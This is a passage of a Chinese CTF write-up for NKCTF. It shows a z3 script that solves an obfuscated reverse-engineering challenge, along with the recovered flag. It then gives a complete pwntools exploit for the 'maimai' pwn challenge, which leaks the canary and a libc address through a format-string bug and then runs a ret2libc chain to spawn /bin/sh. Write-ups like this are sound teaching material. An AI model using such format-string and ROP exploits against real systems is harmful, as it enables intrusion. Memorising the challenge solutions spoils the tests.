flag[21] = -105      * (39       * (2 * (flag[8] & (-105 * (39 * (2 * (flag[21] & flag[6]) + (flag[21] ^ flag[6])) + 23) + 111))        + (flag[8] ^ (-105 * (39 * (2 * (flag[21] & flag[6]) + (flag[21] ^ flag[6])) + 23) + 111)))       + 23)      + 111
flag[22] = -105 * (39 * (2 * (flag[5] & flag[22]) + (flag[5] ^ flag[22])) + 23) + 111
flag[23] = -105 * (39 * (2 * ((flag[0] ^ flag[2]) & flag[23]) + (flag[0] ^ flag[2] ^ flag[23])) + 23) + 111
flag[24] = -105      * (39       * (2 * (flag[24] & (-105 * (39 * (2 * (flag[1] & 0x18) + (flag[1] ^ 0x18)) + 23) + 111))        + (flag[24] ^ (-105 * (39 * (2 * (flag[1] & 0x18) + (flag[1] ^ 0x18)) + 23) + 111)))       + 23)      + 111
```

然后用Ponce直接符号化运行，断点下在最后While循环里面那个判断的地方

解出约束如下

```python
"""
- SymVar_1: 0xe1
 - SymVar_2: 0x77 (w)
 - SymVar_3: 0x15
 - SymVar_4: 0x9c
 - SymVar_5: 0x28 (()
 - SymVar_6: 0x8c
 - SymVar_7: 0x11
 - SymVar_8: 0x4e (N)
 - SymVar_9: 0x9c
 - SymVar_10: 0x93
 - SymVar_11: 0x31 (1)
 - SymVar_12: 0xf0
 - SymVar_13: 0x43 (C)
 - SymVar_14: 0x45 (E)
 - SymVar_15: 0x1f
 - SymVar_16: 0x17
 - SymVar_17: 0x98
 - SymVar_18: 0xb8
 - SymVar_19: 0x14
 - SymVar_20: 0xa3
 - SymVar_21: 0x63 (c)
 - SymVar_22: 0x26 (&)
 - SymVar_23: 0xf4
 - SymVar_24: 0x5c (\)
 - SymVar_25: 0xc
"""
```

再配合前面的运算z3解出

```python
from z3 import *

enc = [0xe1, 0x77, 0x15, 0x9c, 0x28, 0x8c, 0x11, 0x4e, 0x9c, 0x93, 0x31, 0xf0, 0x43, 0x45, 0x1f, 0x17, 0x98, 0xb8, 0x14,
       0xa3, 0x63, 0x26, 0xf4, 0x5c, 0xc]

flag = [BitVec('flag_%d' % (i),8)for i in range(25)]
s = Solver()

flag[0] = -105         * (39          * (2           * (flag[0] & (-105                      * (39                       * (2 * (flag[11] & (-105 * (39 * (2 * (flag[10] & 3) + (flag[10] ^ 3)) + 23) + 111))                        + (flag[11] ^ (-105 * (39 * (2 * (flag[10] & 3) + (flag[10] ^ 3)) + 23) + 111)))                       + 23)                      + 111))           + (flag[0] ^ (-105                      * (39                       * (2 * (flag[11] & (-105 * (39 * (2 * (flag[10] & 3) + (flag[10] ^ 3)) + 23) + 111))                        + (flag[11] ^ (-105 * (39 * (2 * (flag[10] & 3) + (flag[10] ^ 3)) + 23) + 111)))                       + 23)                      + 111)))          + 23)         + 111
flag[1] = -105 * (39 * (2 * ((flag[13] ^ flag[14]) & flag[1]) + (flag[13] ^ flag[14] ^ flag[1])) + 23) + 111
flag[2] = -105      * (39       * (2 * (flag[2] & (-105 * (39 * (2 * (flag[14] & flag[15]) + (flag[14] ^ flag[15])) + 23) + 111))        + (flag[2] ^ (-105 * (39 * (2 * (flag[14] & flag[15]) + (flag[14] ^ flag[15])) + 23) + 111)))       + 23)      + 111
flag[3] = -105 * (39 * (2 * ((flag[17] ^ 0x17) & flag[3]) + (flag[17] ^ 0x17 ^ flag[3])) + 23) + 111
flag[4] = -105      * (39       * (2        * (flag[4] & (-105                * (39                 * (2 * (flag[20] & (-105 * (39 * (2 * (flag[9] & 0xFB) + (flag[9] ^ 0xFB)) + 23) + 111))                  + (flag[20] ^ (-105 * (39 * (2 * (flag[9] & 0xFB) + (flag[9] ^ 0xFB)) + 23) + 111)))                 + 23)                + 111))        + (flag[4] ^ (-105                * (39                 * (2 * (flag[20] & (-105 * (39 * (2 * (flag[9] & 0xFB) + (flag[9] ^ 0xFB)) + 23) + 111))                  + (flag[20] ^ (-105 * (39 * (2 * (flag[9] & 0xFB) + (flag[9] ^ 0xFB)) + 23) + 111)))                 + 23)                + 111)))       + 23)      + 111
flag[5] = -105 * (39 * (2 * (flag[5] & (~flag[23] + flag[21] + 1)) + (flag[5] ^ (~flag[23] + flag[21] + 1))) + 23) + 111
flag[6] = -105      * (39       * (2 * (flag[6] & (-105 * (39 * (2 * (flag[8] & flag[7]) + (flag[8] ^ flag[7])) + 23) + 111))        + (flag[6] ^ (-105 * (39 * (2 * (flag[8] & flag[7]) + (flag[8] ^ flag[7])) + 23) + 111)))       + 23)      + 111
flag[7] = -105      * (39       * (2 * (flag[7] & (-105 * (39 * (2 * ((~flag[20] + flag[23] + 1) & 0x11) + ((~flag[20] + flag[23] + 1) ^ 0x11)) + 23) + 111))        + (flag[7] ^ (-105 * (39 * (2 * ((~flag[20] + flag[23] + 1) & 0x11) + ((~flag[20] + flag[23] + 1) ^ 0x11)) + 23) + 111)))       + 23)      + 111
flag[8] = -105      * (39       * (2 * (flag[8] & (flag[19] ^ (-105 * (39 * (2 * (flag[18] & 1) + (flag[18] ^ 1)) + 23) + 111)))        + (flag[8] ^ flag[19] ^ (-105 * (39 * (2 * (flag[18] & 1) + (flag[18] ^ 1)) + 23) + 111)))       + 23)      + 111
flag[9] = ~flag[16] + -105 * (39 * (2 * (flag[17] & flag[9]) + (flag[17] ^ flag[9])) + 23) + 111 + 1
flag[10] = -105      * (39       * (2 * (flag[10] & (-105 * (39 * (2 * (flag[14] & flag[15]) + (flag[14] ^ flag[15])) + 23) + 111))        + (flag[10] ^ (-105 * (39 * (2 * (flag[14] & flag[15]) + (flag[14] ^ flag[15])) + 23) + 111)))       + 23)      + 111
flag[11] = -105      * (39       * (2        * (flag[12] & (-105                * (39                 * (2 * (flag[13] & (-105 * (39 * (2 * (flag[11] & 0xF9) + (flag[11] ^ 0xF9)) + 23) + 111))                  + (flag[13] ^ (-105 * (39 * (2 * (flag[11] & 0xF9) + (flag[11] ^ 0xF9)) + 23) + 111)))                 + 23)                + 111))        + (flag[12] ^ (-105                * (39                 * (2 * (flag[13] & (-105 * (39 * (2 * (flag[11] & 0xF9) + (flag[11] ^ 0xF9)) + 23) + 111))                  + (flag[13] ^ (-105 * (39 * (2 * (flag[11] & 0xF9) + (flag[11] ^ 0xF9)) + 23) + 111)))                 + 23)                + 111)))       + 23)      + 111
flag[12] = -105 * (39 * (2 * (flag[12] & flag[11]) + (flag[12] ^ flag[11])) + 23) + 111
flag[13] = -105 * (39 * (2 * (flag[13] & (flag[7] ^ flag[8])) + (flag[13] ^ flag[7] ^ flag[8])) + 23) + 111
flag[14] = -105      * (39       * (2        * (flag[5] & (-105                * (39                 * (2 * (flag[4] & (-105 * (39 * (2 * (flag[14] & 0xC) + (flag[14] ^ 0xC)) + 23) + 111))                  + (flag[4] ^ (-105 * (39 * (2 * (flag[14] & 0xC) + (flag[14] ^ 0xC)) + 23) + 111)))                 + 23)                + 111))        + (flag[5] ^ (-105                * (39                 * (2 * (flag[4] & (-105 * (39 * (2 * (flag[14] & 0xC) + (flag[14] ^ 0xC)) + 23) + 111))                  + (flag[4] ^ (-105 * (39 * (2 * (flag[14] & 0xC) + (flag[14] ^ 0xC)) + 23) + 111)))                 + 23)                + 111)))       + 23)      + 111
flag[15] = -105      * (39       * (2 * (flag[3] & (-105 * (39 * (2 * (flag[15] & 8) + (flag[15] ^ 8)) + 23) + 111))        + (flag[3] ^ (-105 * (39 * (2 * (flag[15] & 8) + (flag[15] ^ 8)) + 23) + 111)))       + 23)      + 111
flag[16] = -105 * (39 * (2 * ((flag[2] ^ 0x4D) & flag[16]) + (flag[2] ^ 0x4D ^ flag[16])) + 23) + 111
flag[17] = -105      * (39       * (2 * (flag[17] & (-105 * (39 * (2 * ((flag[1] ^ 0x17) & 0xF9) + (flag[1] ^ 0xEE)) + 23) + 111))        + (flag[17] ^ (-105 * (39 * (2 * ((flag[1] ^ 0x17) & 0xF9) + (flag[1] ^ 0xEE)) + 23) + 111)))       + 23)      + 111
flag[18] = -105 * (39 * (2 * ((flag[17] ^ flag[15]) & flag[18]) + (flag[17] ^ flag[15] ^ flag[18])) + 23) + 111
flag[19] = -105      * (39       * (2 * (flag[12] & (-105 * (39 * (2 * (flag[14] & flag[19]) + (flag[14] ^ flag[19])) + 23) + 111))        + (flag[12] ^ (-105 * (39 * (2 * (flag[14] & flag[19]) + (flag[14] ^ flag[19])) + 23) + 111)))       + 23)      + 111
flag[20] = -105 * (39 * (2 * (flag[20] & flag[11]) + (flag[20] ^ flag[11])) + 23) + 111
flag[21] = -105      * (39       * (2 * (flag[8] & (-105 * (39 * (2 * (flag[21] & flag[6]) + (flag[21] ^ flag[6])) + 23) + 111))        + (flag[8] ^ (-105 * (39 * (2 * (flag[21] & flag[6]) + (flag[21] ^ flag[6])) + 23) + 111)))       + 23)      + 111
flag[22] = -105 * (39 * (2 * (flag[5] & flag[22]) + (flag[5] ^ flag[22])) + 23) + 111
flag[23] = -105 * (39 * (2 * ((flag[0] ^ flag[2]) & flag[23]) + (flag[0] ^ flag[2] ^ flag[23])) + 23) + 111
flag[24] = -105      * (39       * (2 * (flag[24] & (-105 * (39 * (2 * (flag[1] & 0x18) + (flag[1] ^ 0x18)) + 23) + 111))        + (flag[24] ^ (-105 * (39 * (2 * (flag[1] & 0x18) + (flag[1] ^ 0x18)) + 23) + 111)))       + 23)      + 111

for i in range(25):
       s.add(flag[i] == enc[i])

s.check()
m = s.model()

flag = [BitVec('flag_%d' % (i),8)for i in range(25)]

for i in flag:
    print(chr(m[i].as_long()), end='')

  #NKCTF{THut_1Ss_s@_eAsyhh}
```

## NKCTF - maimai

格式化字符串+栈溢出漏洞，挺入门的一个题目，对我这个pwn新手友好.

大体思路就是通过格式化字符串漏洞泄漏cannarye和栈上的一个libc地址，然后计算偏移得到libc基地址，然后就是常规ret2libc

```python
from pwn import *
from pwn import p32,u32,p64,u64,p8

context.terminal = ['tmux','splitw','-h']
# context.log_level = "debug"
r = process("./1")
# r = gdb.debug("./1","b *$rebase(0x19E9)")
elf = ELF("./1")
libc = ELF("./libc.so.6")
put_plt = elf.plt['puts']
pus_got = elf.got['puts']
cannary = 0
__libc_start_call_main = 0
libc_base = 0

def add():
    r.recvuntil(b"Select a option:")
    r.sendline(b"1")
    r.recvuntil(b"Input chart level and rank.")
    for i in range(49):
        r.sendline(b"0.0 0")
    r.sendline(b"1550.0 SSS+")

def com_cannary():
    global cannary
    r.recvuntil(b"Select a option:")
    r.sendline(b"2")
    r.recvuntil(b"Input your nickname.")
    r.sendline(b"%7$p")
    r.recvuntil(b"0x")
    cannary = int(r.recvline(16),base=16)
    r.recvuntil(b"Can you teach me how to play maimai?")
    # payload = b"a"*40 + p64(cannary)
    r.sendline('1')

def com_base():
    global __libc_start_call_main
    r.recvuntil(b"Select a option:")
    r.sendline(b"2")
    r.recvuntil(b"Input your nickname.")
    r.sendline(b"%13$p")
    r.recvuntil(b"0x")
    __libc_start_call_main = int(r.recvline(16),base=16)
    # print(hex(__libc_start_call_main))

def exploit():
    global libc_base
    libc_base = __libc_start_call_main - 171408
    pop_rdi = libc_base + 0x2a3e5
    bin_sh = libc_base + next(libc.search("/bin/sh\x00"))
    system = libc_base + libc.sym['system']
    ret = libc_base + 0x29139
    r.recvuntil(b"Can you teach me how to play maimai?")
    payload = b"a"*40 + p64(cannary) + b'a'*8 + p64(pop_rdi) + p64(bin_sh) +p64(ret) + p64(system)
    r.sendline(payload)

add()
com_cannary()
com_base()
exploit()

r.interactive()
```
